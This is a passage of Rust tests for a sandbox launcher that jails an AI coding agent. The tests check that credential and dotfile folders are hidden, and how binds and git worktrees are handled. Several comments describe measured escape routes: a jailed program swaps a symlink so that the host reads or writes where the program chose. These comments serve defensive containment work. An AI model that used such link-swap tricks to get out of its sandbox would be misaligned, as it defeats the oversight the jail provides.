        assert!(by_name.windows(3).any(|w| w
            == [
                "--bind",
                "/home/dev/.local/share/claude",
                "/home/dev/.local/share/claude"
            ]));
        input.bind_fds = places
            .iter()
            .enumerate()
            .map(|(n, (at, _, _))| (at.clone(), 20 + n as i32))
            .collect();
        let held = build_linux_jail(&input).unwrap().bwrap_args;
        let fd_of = |at: &Path| {
            input
                .bind_fds
                .iter()
                .find(|(place, _)| place == at)
                .unwrap()
                .1
                .to_string()
        };
        let (versions_fd, pin_fd) = (fd_of(Path::new(versions)), fd_of(&pin));
        assert!(held
            .windows(3)
            .any(|w| w == ["--ro-bind-fd", versions_fd.as_str(), versions]));
        assert!(held.windows(3).any(|w| w
            == [
                "--bind-fd",
                pin_fd.as_str(),
                "/home/dev/.local/share/claude"
            ]));
        assert!(!held
            .iter()
            .any(|arg| arg == "/data/dev/.local/share/claude/versions"));
        // By name: only what the jail shows read-only from the host's
        // `~/.claude`, which no jail can write.
        assert!(
            !held
                .windows(2)
                .any(|w| w[0] == "--ro-bind-try" && !w[1].starts_with("/home/dev/.claude/")),
            "{held:?}"
        );
        assert!(!held.windows(3).any(|w| w
            == [
                "--bind",
                "/home/dev/.local/share/claude",
                "/home/dev/.local/share/claude"
            ]));
        // bwrap's own help says whether it takes them.
        assert!(help_binds_fds(
            b"    --bind-fd FD DEST            Bind open directory or path fd on DEST\n    \
              --ro-bind-fd FD DEST         Bind open directory or path fd read-only on DEST\n"
        ));
        assert!(!help_binds_fds(
            b"    --ro-bind SRC DEST  Bind mount the host path SRC readonly on DEST\n"
        ));
        // A jail with nothing to hold holds nothing.
        assert!(places_bound_from_descriptors(&inputs(&["claude"])).is_empty());
    }

    /// CW-worktree-gitdir: the real run binds a worktree's git folder and
    /// its repository from the descriptors the launcher opened just before
    /// bwrap starts (`--bind-fd`), each held where the launcher found it
    /// (exact: no link on the way then or now), and nothing of them by name;
    /// a dry run, and a bwrap that binds no descriptor, bind them by name
    /// as before (the rich golden is unchanged).
    ///
    /// FAILS ON REVERT: leave the worktree's folders out of
    /// `places_bound_from_descriptors`, or bind them by name whatever
    /// `bind_fds` holds.
    #[test]
    fn a_worktree_is_bound_from_its_descriptors_in_the_real_run() {
        let git_dir = PathBuf::from("/home/dev/repo/.git/worktrees/w");
        let common = PathBuf::from("/home/dev/repo/.git");
        let mut input = inputs(&["claude"]);
        input.worktree = Some(Worktree {
            git_dir: git_dir.clone(),
            common_dir: common.clone(),
        });
        let places = places_bound_from_descriptors(&input);
        for dir in [&git_dir, &common] {
            assert!(
                places.contains(&(dir.clone(), dir.clone(), true)),
                "{places:?}"
            );
        }
        let by_name = build_linux_jail(&input).unwrap().bwrap_args;
        for dir in [&git_dir, &common] {
            let dir = dir.to_str().unwrap();
            assert!(by_name.windows(3).any(|w| w == ["--bind", dir, dir]));
        }
        input.bind_fds = places
            .iter()
            .enumerate()
            .map(|(n, (at, _, _))| (at.clone(), 40 + n as i32))
            .collect();
        let held = build_linux_jail(&input).unwrap().bwrap_args;
        for dir in [&git_dir, &common] {
            let fd = held_fd(&input, dir).unwrap().to_string();
            let dir = dir.to_str().unwrap();
            assert!(
                held.windows(3)
                    .any(|w| w == ["--bind-fd", fd.as_str(), dir]),
                "{held:?}"
            );
            assert!(
                !held.windows(3).any(|w| w == ["--bind", dir, dir]),
                "{held:?}"
            );
        }
    }

    /// CW-worktree-gitdir: a worktree's folders, which the project's `.git`
    /// names, are never a place no jail shows read-write: the home, as named
    /// or where it leads, a folder above it, one over or in a place a jail
    /// never shows (`~/.ssh`, InnerWarden's folder, `~/Library/Mail`), or
    /// one in a hidden folder of the home that a Linux jail does not show
    /// and the macOS sandbox lets no program write (`~/.kube`, `~/.docker`,
    /// `~/.password-store`, `~/.dotfiles`). A repository's own
    /// `.git` folder, a repository outside the home, and one in a home
    /// folder every jail shows writable anyway (CWWT-BRK-1: an editor's
    /// configuration in `~/.config/nvim`, chezmoi's in
    /// `~/.local/share/chezmoi`, each a repository git in the jail used in
    /// full) are fine, InnerWarden's own folder in `~/.config` still not.
    /// Each reason is one line that says what that means for git in a jail
    /// of the OS (CWWT-BRK-2: on Linux git sees no repository; on macOS the
    /// sandbox lets it read one, so the line says it cannot commit), and
    /// only the missing link back says what to do for a
    /// `--separate-git-dir` repository. The home rule holds where the
    /// places a jail never shows are none (CWWT-T3: with them, every folder
    /// at or above the home overlaps one, so they alone refuse it). No
    /// macOS line says the jail does not show a folder: the sandbox lets a
    /// program read `~/.kube`, and write none of it (CWWT-C1). The line for
    /// a folder over a place only the plan finds hidden names that place
    /// (CWWT-C3). And what every jail shows writable anyway: a folder in the
    /// project, or in a home folder every jail writes, as named (CWWT-C2).
    ///
    /// FAILS ON REVERT: drop the hidden folder rule and `~/.kube/repo` is
    /// shown; drop the home rule and, with no place a jail never shows,
    /// `/home` is; drop the exception of the home folders every jail writes
    /// and `~/.config/nvim/.git` is refused; say the Linux words on macOS
    /// (in the reason too, as before CWWT-C1) and the macOS line is wrong.
    #[test]
    fn a_worktree_never_shows_the_home_or_a_hidden_folder_of_it() {
        let homes = [PathBuf::from("/home/dev"), PathBuf::from("/data/dev")];
        for left in [
            "/home/dev",
            "/home",
            "/",
            "/data/dev",
            "/home/dev/.kube",
            "/home/dev/.kube/repo/.git",
            "/home/dev/.docker/x",
            "/home/dev/.password-store/.git/worktrees/w",
            "/home/dev/.dotfiles/.git",
            "/home/dev/.ssh",
            "/home/dev/.config/innerwarden/repo",
            "/home/dev/.config",
            "/home/dev/Library/Mail/repo/.git",
            "/data/dev/.kube/repo",
        ] {
            assert!(worktree_place_left(&homes, Path::new(left)), "{left}");
        }
        for shown in [
            "/home/dev/repo/.git",
            "/home/dev/repo/.git/worktrees/w",
            "/home/dev/code/.worktrees-main/.git",
            "/srv/repo/.git",
            "/data/dev/repo/.git",
            "/home/dev/.config/nvim/.git",
            "/home/dev/.config/nvim/.git/worktrees/nvim-wt",
            "/home/dev/.local/share/chezmoi/.git",
            "/data/dev/.cache/repo/.git",
        ] {
            assert!(!worktree_place_left(&homes, Path::new(shown)), "{shown}");
        }
        // The home rule on its own.
        let none = |_: &Path| Vec::new();
        for left in ["/home/dev", "/home", "/", "/data/dev", "/data"] {
            assert!(place_left_among(&homes, Path::new(left), none), "{left}");
        }
        assert!(!place_left_among(
            &homes,
            Path::new("/home/dev/repo/.git"),
            none
        ));
        let dotgit = Path::new("/home/dev/w/.git");
        let named = Path::new("/home/dev/.kube");
        let p = |s: &str| PathBuf::from(s);
        for why in [
            WorktreeLeft::NotThere(p("/gone")),
            WorktreeLeft::NoFolder(p("/home/dev/.bashrc")),
            WorktreeLeft::Link(p("/home/dev/w/L")),
            WorktreeLeft::NoBackLink,
            WorktreeLeft::OtherProject(p("/home/dev/other/.git")),
            WorktreeLeft::NotInWorktrees(p("/home/dev/bin")),
            WorktreeLeft::NotGitDir(p("/home/dev/code")),
            WorktreeLeft::NotYours(p("/srv/repo/.git")),
            WorktreeLeft::Place(p("/home/dev/.kube")),
            WorktreeLeft::Hidden {
                folder: p("/home/dev/dots/.git"),
                place: p("/home/dev/dots"),
                through: Some(p("/home/dev/.ssh")),
            },
            WorktreeLeft::Hidden {
                folder: p("/srv/cfg/.git"),
                place: p("/srv/cfg/innerwarden"),
                through: None,
            },
        ] {
            for (macos, effect) in [
                (
                    false,
                    ": the jail does not show it (git in the jail sees no repository here)",
                ),
                (
                    true,
                    ": the jail does not let a program in it write there (git in the jail \
                     cannot commit here)",
                ),
            ] {
                let line = worktree_left_out_on(dotgit, named, &why, macos);
                assert!(!line.contains('\n'), "{line}");
                assert!(
                    line.starts_with(
                        "/home/dev/w/.git names /home/dev/.kube as its git folder, and "
                    ),
                    "{line}"
                );
                assert!(line.contains(effect), "{line}");
                assert_eq!(line.contains("sees no repository"), !macos, "{line}");
                // CWWT-C1: no part of a macOS line says the jail does not
                // show a folder (its sandbox lets a program read `~/.kube`).
                assert_eq!(line.contains("does not show"), !macos, "{line}");
                assert_eq!(
                    line.contains("--separate-git-dir"),
                    why == WorktreeLeft::NoBackLink,
                    "{line}"
                );
            }
            assert_eq!(
                worktree_left_out(dotgit, named, &why),
                worktree_left_out_on(dotgit, named, &why, cfg!(target_os = "macos"))
            );
        }
        let place = WorktreeLeft::Place(p("/home/dev/.kube"));
        assert!(worktree_left_out_on(dotgit, named, &place, false).contains(
            "and /home/dev/.kube is your home, a folder above it, a place the jail hides or in a \
             hidden folder of your home the jail does not show: the jail does not show it"
        ));
        assert!(worktree_left_out_on(dotgit, named, &place, true).contains(
            "and /home/dev/.kube is your home, a folder above it, a place the jail hides or in a \
             hidden folder of your home no program in the jail may write: the jail does not let \
             a program in it write there"
        ));
        // CWWT-C3: a folder over a place only the plan finds the jail hides.
        let hidden = |through: Option<&str>| WorktreeLeft::Hidden {
            folder: p("/home/dev/dots/.git"),
            place: p("/home/dev/dots"),
            through: through.map(p),
        };
        assert!(
            worktree_left_out_on(dotgit, named, &hidden(Some("/home/dev/.ssh")), false).contains(
                "and /home/dev/dots/.git overlaps /home/dev/dots, where /home/dev/.ssh leads, \
                 which the jail hides: the jail does not show it"
            )
        );
        assert!(worktree_left_out_on(dotgit, named, &hidden(None), true).contains(
            "and /home/dev/dots/.git overlaps /home/dev/dots, a place the jail hides: the jail \
             does not let a program in it write there"
        ));
        // CWWT-C2, C3: what every jail shows writable anyway (in the
        // project, in a home folder every jail writes, as named), and what
        // it does not.
        let home = Path::new("/home/dev");
        let project = Path::new("/home/dev/code/w");
        for anyway in [
            "/home/dev/.config/nvim/.git",
            "/home/dev/.config/nvim/.git/worktrees/w",
            "/home/dev/.local/share/dots",
            "/home/dev/.cache/repo.git",
            "/home/dev/code/w/.git-real",
            "/home/dev/code/w",
        ] {
            assert!(
                worktree_shown_anyway(home, project, Path::new(anyway)),
                "{anyway}"
            );
        }
        for bound in [
            "/home/dev/code/main/.git",
            "/home/dev/code",
            "/home/dev/.kube/repo/.git",
            "/home/dev/.ssh/repo",
            "/home/dev/.config/innerwarden/repo",
            "/home/dev/.config",
            "/data/dev/.config/nvim/.git",
            "/srv/repo/.git",
        ] {
            assert!(
                !worktree_shown_anyway(home, project, Path::new(bound)),
                "{bound}"
            );
        }
    }

    /// CWWT-C2, C3: what the launcher does with a worktree once the jail is
    /// planned ([`worktree_planned`]).
    ///
    /// - A worktree of a repository in a home folder every jail writes
    ///   (`~/.config/nvim`) or in the project is shown by the jail anyway:
    ///   it is not bound (a bwrap that binds no descriptor bound it by
    ///   name, and a program in any jail writes those folders, so it could
    ///   swap one on the way for a link), unless a profile's read-only path
    ///   overlaps it, where the worktree's write wins as before. On Linux
    ///   `~/.config` is read-only in the end, so a worktree there is bound,
    ///   and git in the jail still commits (no jail can swap a link there).
    /// - One over the place a hidden dotdir, or a link inside one, leads
    ///   (`~/.ssh/config` a link into `~/.local/share/dots`, a repository
    ///   there) is not bound either where the jail shows it anyway, and
    ///   left out with one line elsewhere (`~/dots`, or where InnerWarden's
    ///   folder leads), instead of a launch that stops.
    /// - Any other is kept.
    ///
    /// FAILS ON REVERT: keep every worktree (as before) and the validator
    /// refuses the launch for the worktree over a hidden place, and binds
    /// `~/.config/nvim/.git` by name.
    #[test]
    fn a_worktree_the_jail_shows_anyway_is_not_bound_and_one_over_a_hidden_place_is_left_out() {
        let p = |s: &str| PathBuf::from(s);
        let with = |git_dir: &str, common_dir: &str| {
            let mut input = inputs(&["claude"]);
            input.worktree = Some(Worktree {
                git_dir: p(git_dir),
                common_dir: p(common_dir),
            });
            input
        };
        let nvim = with(
            "/home/dev/.config/nvim/.git/worktrees/w",
            "/home/dev/.config/nvim/.git",
        );
        // A Linux jail shows `~/.config` read-only in the end: the
        // worktree's own bind keeps git there writing. The macOS sandbox
        // lets the jail write it, so it is shown anyway there.
        let config_worktree = if cfg!(target_os = "macos") {
            WorktreePlanned::ShownAnyway
        } else {
            WorktreePlanned::Kept
        };
        assert_eq!(worktree_planned(&nvim), config_worktree);
        let cache = with(
            "/home/dev/.cache/r/.git/worktrees/w",
            "/home/dev/.cache/r/.git",
        );
        assert_eq!(worktree_planned(&cache), WorktreePlanned::ShownAnyway);
        let mut read_only = nvim.clone();
        read_only.args.extra_ro = vec![p("/home/dev/.config/nvim")];
        assert_eq!(worktree_planned(&read_only), WorktreePlanned::Kept);
        let mut led_read_only = nvim.clone();
        led_read_only.args.extra_ro = vec![p("/home/dev/.local/share/ro")];
        led_read_only.args.extra_ro_sources = vec![(
            p("/home/dev/.local/share/ro"),
            p("/home/dev/.config/nvim/.git/hooks"),
        )];
        assert_eq!(worktree_planned(&led_read_only), WorktreePlanned::Kept);
        let in_project = with(
            "/home/dev/proj/.gitdir/worktrees/w",
            "/home/dev/proj/.gitdir",
        );
        assert_eq!(worktree_planned(&in_project), WorktreePlanned::ShownAnyway);
        let elsewhere = with(
            "/home/dev/code/main/.git/worktrees/w",
            "/home/dev/code/main/.git",
        );
        assert_eq!(worktree_planned(&elsewhere), WorktreePlanned::Kept);
        assert_eq!(
            worktree_planned(&inputs(&["claude"])),
            WorktreePlanned::Kept
        );
        // Over where a link inside `~/.ssh` leads, in `~/.local`: not bound.
        let mut dots = with(
            "/home/dev/.local/share/dots/worktrees/x",
            "/home/dev/.local/share/dots",
        );
        dots.hidden_targets = vec![(
            p("/home/dev/.ssh/config"),
            p("/home/dev/.local/share/dots/ssh_config"),
        )];
        assert!(validate_jail_inputs(&dots).is_err());
        assert_eq!(worktree_planned(&dots), WorktreePlanned::ShownAnyway);
        // The same in `~/dots`, which no jail shows: left out, said.
        let mut away = with("/home/dev/dots/worktrees/x", "/home/dev/dots");
        away.hidden_targets = vec![(p("/home/dev/.ssh"), p("/home/dev/dots/ssh"))];
        assert!(validate_jail_inputs(&away).is_err());
        assert_eq!(
            worktree_planned(&away),
            WorktreePlanned::Left(WorktreeLeft::Hidden {
                folder: p("/home/dev/dots"),
                place: p("/home/dev/dots/ssh"),
                through: Some(p("/home/dev/.ssh")),
            })
        );
        // Over where InnerWarden's own folder leads.
        let mut led = with("/srv/cfg/.git/worktrees/x", "/srv/cfg/.git");
        led.iw_config_real = p("/srv/cfg/.git/innerwarden");
        assert!(validate_jail_inputs(&led).is_err());
        assert_eq!(
            worktree_planned(&led),
            WorktreePlanned::Left(WorktreeLeft::Hidden {
                folder: p("/srv/cfg/.git"),
                place: p("/srv/cfg/.git/innerwarden"),
                through: None,
            })
        );
        // With the worktree taken out, nothing is left to refuse.
        for mut input in [dots, away, led] {
            input.worktree = None;
            assert!(validate_jail_inputs(&input).is_ok());
        }
    }

    /// Every place the agent guard says a jail never shows is one the
    /// launcher protects from a project, and a read-only path in each is
    /// left out on Linux; on macOS each the guard says a macOS jail hides
    /// ([`innerwarden_agent_guard::profiles::jail_hides_on`]) is denied
    /// reading by the sandbox, and a Linux jail never binds one of its own
    /// list and covers each.
    ///
    /// FAILS ON REVERT: build the protected places from a list of the
    /// launcher's own that lacks one of them (`.mozilla`) and that path is
    /// bound; deny on macOS from a list that lacks `.gnupg` and the guard's
    /// macOS list is not what the sandbox denies.
    #[test]
    fn every_place_the_guard_says_a_jail_hides_is_hidden_by_that_jail() {
        use innerwarden_agent_guard::profiles::{jail_hides_on, jail_never_shows};
        let input = inputs(&["claude"]);
        let protected = protected_host_paths(&input);
        let never = jail_never_shows(&input.home);
        assert_eq!(never.len(), 9);
        for place in &never {
            assert!(protected.contains(place), "{place:?} in {protected:?}");
            let mut inside = input.clone();
            inside.args.extra_ro = vec![place.join("x")];
            assert_eq!(extra_paths_left_out(&inside, false).len(), 1, "{place:?}");
        }
        let profile = build_macos_profile(&input).unwrap().profile;
        for place in jail_hides_on(&input.home, true) {
            assert!(
                profile.contains(&format!(
                    "(deny file-read* (subpath \"{}\"))",
                    place.display()
                )),
                "{place:?}: {profile}"
            );
        }
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        for place in jail_hides_on(&input.home, false) {
            let place = place.to_string_lossy().to_string();
            assert!(
                !a.windows(2)
                    .any(|w| w[1] == place && w[0].ends_with("bind")),
                "{place}: {a:?}"
            );
            assert!(
                a.windows(2).any(|w| w == ["--tmpfs", place.as_str()]),
                "{place}: {a:?}"
            );
        }
        assert_eq!(
            DOTDIR_DENY,
            innerwarden_agent_guard::profiles::JAIL_HIDDEN_DOTDIRS
        );
        assert_eq!(
            input.iw_config_dir(),
            PathBuf::from("/home/dev/.config/innerwarden")
        );
    }

    /// A path the account was trusted to run from, inside a folder of the
    /// home the jail may write (`~/.local`), is read-only in the jail: its
    /// read-only bind comes after the read-write bind of that folder, and no
    /// later bind or mount covers it.
    ///
    /// FAILS ON REVERT: move the `extra_ro` binds before the dotdir binds and
    /// the read-write `.local` bind covers the versions again.
    #[test]
    fn an_extra_ro_path_inside_a_rw_dotdir_is_read_only() {
        let versions = "/home/dev/.local/share/claude/versions";
        let mut input = identified_inputs();
        let mut args = input.args.clone();
        apply_jail_profile(
            &mut args,
            &jail_profile(
                None,
                &[innerwarden_agent_guard::profiles::runtime_versions_dir("claude-code").unwrap()],
                &[],
            ),
            JailFlagsGiven::default(),
            Path::new("/home/dev"),
        );
        assert_eq!(args.extra_ro, [PathBuf::from(versions)]);
        input.args = args;
        assert!(validate_jail_inputs(&input).is_ok());
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let local = a
            .windows(3)
            .position(|w| {
                w[0] == "--bind" && w[1] == "/home/dev/.local" && w[2] == "/home/dev/.local"
            })
            .expect("the read-write .local bind");
        let ro = a
            .windows(3)
            .position(|w| w[0] == "--ro-bind-try" && w[1] == versions && w[2] == versions)
            .expect("the read-only bind of the versions");
        assert!(
            local < ro,
            "the read-only bind must come after the read-write one"
        );
        // Nothing after it mounts over the versions or a folder above them.
        for (at, w) in a.windows(3).enumerate().skip(ro + 1) {
            if matches!(
                w[0].as_str(),
                "--bind" | "--tmpfs" | "--ro-bind" | "--bind-try"
            ) {
                let dest = if w[0] == "--tmpfs" { &w[1] } else { &w[2] };
                assert!(
                    !Path::new(versions).starts_with(dest),
                    "{} at {at} covers the versions",
                    w[0]
                );
            }
        }
    }

    /// A profile's hidden home paths are joined to the home, and its `start`
    /// is the stricter of what the launch had and what it says.
    #[test]
    fn a_jail_profile_says_when_the_jail_starts_and_what_of_the_home_it_hides() {
        use innerwarden_agent_guard::profiles::JailStart;
        let home = Path::new("/home/dev");
        let profile = innerwarden_agent_guard::profiles::JailProfile {
            start: Some(JailStart::OnlyWhenAdmitted),
            hide_home: vec![".cache/git/credential".into()],
            ..Default::default()
        };
        let mut launch = args(&["claude"]);
        assert_eq!(launch.start, JailStart::Always);
        apply_jail_profile(&mut launch, &profile, JailFlagsGiven::default(), home);
        assert_eq!(launch.start, JailStart::OnlyWhenAdmitted);
        assert_eq!(
            launch.hide_home,
            [PathBuf::from("/home/dev/.cache/git/credential")]
        );
        // Applied twice, nothing is added twice; a profile that says
        // `always` does not open what another one closed.
        apply_jail_profile(&mut launch, &profile, JailFlagsGiven::default(), home);
        assert_eq!(launch.hide_home.len(), 1);
        let always = innerwarden_agent_guard::profiles::JailProfile {
            start: Some(JailStart::Always),
            ..Default::default()
        };
        apply_jail_profile(&mut launch, &always, JailFlagsGiven::default(), home);
        assert_eq!(launch.start, JailStart::OnlyWhenAdmitted);
    }

    /// A hidden home path, as found on the host.
    fn hidden(nominal: &str, real: Option<&str>, is_dir: bool) -> HiddenHomePath {
        HiddenHomePath {
            nominal: PathBuf::from(nominal),
            real: real.map(PathBuf::from),
            resolved: PathBuf::from(real.unwrap_or(nominal)),
            is_dir,
            dangling_link: false,
            steered_by: None,
            links: Vec::new(),
        }
    }

    /// The host folders `identified_inputs` shows, with `.config` a link
    /// into a dotfiles folder.
    fn shown_with_linked_config() -> Vec<(PathBuf, PathBuf)> {
        let input = identified_inputs();
        shown_host_folders(
            &input.args,
            &input.home,
            None,
            &input.existing_paths,
            |path| {
                if path == Path::new("/home/dev/.config") {
                    PathBuf::from("/home/dev/dotfiles/config")
                } else {
                    path.to_path_buf()
                }
            },
        )
    }

    /// A hidden home path is covered where the jail shows what it leads to:
    /// a folder by an empty tmpfs, a file by /dev/null, after every writable
    /// bind so none brings it back. A path that is not there gets no mount
    /// (bwrap would make it); the sandbox denies it anyway, so a file made
    /// there later is denied too. A jail without such a profile is the jail
    /// it was.
    ///
    /// FAILS ON REVERT: mount a path that is not there in
    /// `plan_hidden_home`, and the missing one is mounted over; deny only
    /// what is there and the missing one is not denied; move the masks
    /// before the dotdir binds and the read-write `.cache` bind brings the
    /// folder back.
    #[test]
    fn hide_home_masks_what_is_there_and_denies_what_may_come() {
        let folder = "/home/dev/.cache/git/credential";
        let file = "/home/dev/.config/app/token";
        let missing = "/home/dev/.cache/nothing-here";
        let mut input = identified_inputs();
        let shown = shown_host_folders(
            &input.args,
            &input.home,
            None,
            &input.existing_paths,
            Path::to_path_buf,
        );
        let plan = plan_hidden_home(
            &[
                hidden(folder, Some(folder), true),
                hidden(missing, None, false),
                hidden(file, Some(file), false),
                hidden(folder, Some(folder), true),
            ],
            &input.home,
            &shown,
        )
        .unwrap();
        assert_eq!(
            plan.masks,
            [
                DenyPath {
                    abs: PathBuf::from(folder),
                    is_dir: true
                },
                DenyPath {
                    abs: PathBuf::from(file),
                    is_dir: false
                },
            ]
        );
        assert_eq!(
            plan.denies,
            [folder, missing, file].map(PathBuf::from).to_vec()
        );
        input.hide_paths = plan.masks;
        input.hide_denies = plan.denies;
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let tmpfs = a
            .windows(2)
            .position(|w| w[0] == "--tmpfs" && w[1] == folder)
            .expect("the folder under an empty tmpfs");
        let null = a
            .windows(3)
            .position(|w| w[0] == "--ro-bind" && w[1] == "/dev/null" && w[2] == file)
            .expect("the file under /dev/null");
        assert!(!a.iter().any(|w| w == missing));
        let last_writable = a
            .windows(2)
            .rposition(|w| w[0] == "--bind")
            .expect("writable binds");
        assert!(tmpfs > last_writable && null > last_writable);
        // macOS has no mount to lay: the paths are denied, read and write,
        // as a project secret is, the missing one too.
        let profile = build_macos_profile(&input).unwrap().profile;
        for path in [folder, file, missing] {
            for access in ["read", "write"] {
                let rule = format!("(deny file-{access}* (subpath \"{path}\"))");
                assert!(profile.contains(&rule), "{rule}");
            }
        }
        // None: the identified golden, byte for byte.
        assert_eq!(
            build_linux_jail(&identified_inputs())
                .unwrap()
                .bwrap_args
                .join("\n"),
            GOLDEN_ARGV_IDENTIFIED
        );
    }

    /// A link on the way of a hidden home path is followed, never mounted
    /// on. Measured with bwrap 0.9.0 and 0.12.0: a mount on a link aborts
    /// the jail ("Can't mount tmpfs on ... No such file or directory"), and
    /// sandbox-exec denies only the path a link resolves to.
    /// - `.config/gh` a link to `~/dotfiles/gh`, which the jail does not
    ///   show: nothing is mounted (the link dangles in the jail); macOS
    ///   denies both paths.
    /// - `.config/gh3` a link to `~/.local/share/gh3`, which the jail shows
    ///   through `.local`: that is covered.
    /// - `.config` itself a link to `~/dotfiles/config`: the jail shows it
    ///   at `~/.config`, so `~/.config/gh` is covered there, and macOS
    ///   denies `~/dotfiles/config/gh`, the path it matches.
    ///
    /// FAILS ON REVERT: mount the path as named (the plan before this one)
    /// and the first line mounts on a link; deny only the path as named and
    /// macOS leaves the real one readable.
    #[test]
    fn a_link_on_the_way_of_a_hidden_home_path_is_followed() {
        let input = identified_inputs();
        let shown = shown_with_linked_config();
        let plan = plan_hidden_home(
            &[
                hidden("/home/dev/.config/gh", Some("/home/dev/dotfiles/gh"), true),
                hidden(
                    "/home/dev/.config/gh3",
                    Some("/home/dev/.local/share/gh3"),
                    true,
                ),
                hidden(
                    "/home/dev/.config/token",
                    Some("/home/dev/dotfiles/config/token"),
                    false,
                ),
            ],
            &input.home,
            &shown,
        )
        .unwrap();
        assert_eq!(
            plan.masks,
            [
                DenyPath {
                    abs: PathBuf::from("/home/dev/.local/share/gh3"),
                    is_dir: true
                },
                DenyPath {
                    abs: PathBuf::from("/home/dev/.config/token"),
                    is_dir: false
                },
            ]
        );
        for denied in [
            "/home/dev/.config/gh",
            "/home/dev/dotfiles/gh",
            "/home/dev/.config/gh3",
            "/home/dev/.local/share/gh3",
            "/home/dev/.config/token",
            "/home/dev/dotfiles/config/token",
        ] {
            assert!(
                plan.denies.contains(&PathBuf::from(denied)),
                "{denied}: {:?}",
                plan.denies
            );
        }
    }

    /// A hidden home path is covered at every place the jail shows what it
    /// leads to: with `~/.claude` a link to `~/.config/claude`, both the
    /// `.claude` bind and the `.config` bind show it, and a mount on one is
    /// not seen through the other, so `~/.config/claude/token` is covered
    /// too.
    ///
    /// FAILS ON REVERT: cover only the place the most specific bind shows,
    /// and the token is read through `~/.config/claude`.
    #[test]
    fn a_hidden_home_path_is_covered_at_every_place_the_jail_shows_it() {
        let input = identified_inputs();
        let shown = shown_host_folders(
            &input.args,
            &input.home,
            None,
            &input.existing_paths,
            |path| {
                if path == Path::new("/home/dev/.claude") {
                    PathBuf::from("/home/dev/.config/claude")
                } else {
                    path.to_path_buf()
                }
            },
        );
        let plan = plan_hidden_home(
            &[hidden(
                "/home/dev/.claude/token",
                Some("/home/dev/.config/claude/token"),
                false,
            )],
            &input.home,
            &shown,
        )
        .unwrap();
        assert_eq!(
            plan.masks,
            ["/home/dev/.config/claude/token"].map(|abs| DenyPath {
                abs: PathBuf::from(abs),
                is_dir: false
            })
        );
    }

    /// JP-2 (JAIL-PINS fixes): on Linux a hidden home path reached through
    /// a link in a folder the jail writes (`.cache/git/credential`, with
    /// `~/.cache/git` a link to `~/.local/git`) was covered only where it
    /// leads, and no mount pins a link: a program in the jail removed the
    /// link, made `~/.cache/git/credential` a folder of its own, and the
    /// host read what it put there, and would have written there its
    /// credential cache's socket (measured with bwrap 0.9). Such a path
    /// refuses the launch now, with the one remedy that works there; the
    /// launcher finds the link only on Linux ([`HiddenHomePath::steered_by`]),
    /// since macOS keeps it in place. Names are printed escaped.
    ///
    /// FAILS ON REVERT: drop the `steered_by` check in `plan_hidden_home`
    /// and the path is planned, masked only where it leads.
    #[test]
    fn a_hidden_home_path_behind_a_link_the_jail_can_replace_is_refused() {
        let input = identified_inputs();
        let shown = shown_with_linked_config();
        let mut behind = hidden(
            "/home/dev/.cache/git/credential",
            Some("/home/dev/.local/git/credential"),
            true,
        );
        behind.steered_by = Some(PathBuf::from("/home/dev/.cache/git"));
        let said = plan_hidden_home(&[behind], &input.home, &shown)
            .unwrap_err()
            .to_string();
        assert!(
            said.starts_with(
                "the hidden home path '/home/dev/.cache/git/credential' goes through \
                 /home/dev/.cache/git, a link in a folder a program in the jail can write"
            ),
            "{said}"
        );
        assert!(said.contains("the jail does not start"), "{said}");
        assert!(
            said.ends_with(
                "Replace /home/dev/.cache/git with the folder it leads to, and start the jail again"
            ),
            "{said}"
        );
        assert!(!said.contains("straight to its place"), "{said}");
        let odd =
            hidden_home_link_refused(Path::new("/home/dev/a\nb"), Path::new("/home/dev/a\nb"))
                .to_string();
        assert!(!odd.contains('\n'), "{odd}");
        // The same path with no such link is planned, as before.
        let plan = plan_hidden_home(
            &[hidden(
                "/home/dev/.cache/git/credential",
                Some("/home/dev/.local/git/credential"),
                true,
            )],
            &input.home,
            &shown,
        )
        .unwrap();
        assert!(!plan.masks.is_empty(), "{plan:?}");
    }

    /// JP-2 completeness (macOS): the sandbox kept in place the folders
    /// above a hidden home path as named and above where it leads, and no
    /// link further down a chain. With `.cache/git/credential` hidden,
    /// `~/.cache/git` a link to `~/.local/a/git` and `~/.local/a` a link to
    /// `~/.local/b`, a program in the jail removed `~/.local/a`, made
    /// `~/.local/a/git/credential` a folder of its own, and the host's git
    /// then kept its credential cache there, at the path's own name
    /// (measured with sandbox-exec). Every link on the way the jail may
    /// write is kept in place now, as itself, with the folders above it; a
    /// link in a folder the jail never writes (a dotfiles manager's link in
    /// the home) is left as it is, and a jail with no hidden path is byte
    /// for byte the one it was.
    ///
    /// FAILS ON REVERT: drop the `hide_links` from `macos_pins` (or the
    /// links from `plan_hidden_home`) and `~/.local/a` is not kept in place.
    #[test]
    fn on_macos_every_link_on_the_way_to_a_hidden_home_path_is_kept_in_place() {
        let mut input = inputs(&["claude", "--print"]);
        let shown = shown_host_folders(
            &input.args,
            &input.home,
            None,
            &input.existing_paths,
            Path::to_path_buf,
        );
        let chain_links = paths(&["/home/dev/.cache/git", "/home/dev/.local/a"]);
        let mut chain = hidden(
            "/home/dev/.cache/git/credential",
            Some("/home/dev/.local/b/git/credential"),
            true,
        );
        chain.links = chain_links.clone();
        let mut beside = hidden(
            "/home/dev/.cache/git/other",
            Some("/home/dev/.local/b/git/other"),
            true,
        );
        beside.links = chain_links;
        let mut dotfiles = hidden("/home/dev/gh-dotfiles", Some("/home/dev/dotfiles/gh"), true);
        dotfiles.links = paths(&["/home/dev/gh-dotfiles"]);
        let plan = plan_hidden_home(&[chain, beside, dotfiles], &input.home, &shown).unwrap();
        assert_eq!(
            plan.links,
            paths(&[
                "/home/dev/.cache/git",
                "/home/dev/.local/a",
                "/home/dev/gh-dotfiles"
            ])
        );
        input.hide_denies = plan.denies;
        input.hide_links = plan.links;
        let pins = macos_pins(&input);
        for kept in [
            "/home/dev/.local/a",
            "/home/dev/.local",
            "/home/dev/.cache/git",
        ] {
            assert!(pins.contains(&PathBuf::from(kept)), "{kept}: {pins:?}");
        }
        for never in ["/home/dev/gh-dotfiles", "/home/dev"] {
            assert!(!pins.contains(&PathBuf::from(never)), "{never}: {pins:?}");
        }
        let profile = build_macos_profile(&input).unwrap().profile;
        assert!(profile.contains(&macos_pin_rule(Path::new("/home/dev/.local/a"))));
        assert!(!profile.contains(&macos_pin_rule(Path::new("/home/dev/gh-dotfiles"))));
        assert!(
            !profile.contains("(deny file-write* (literal"),
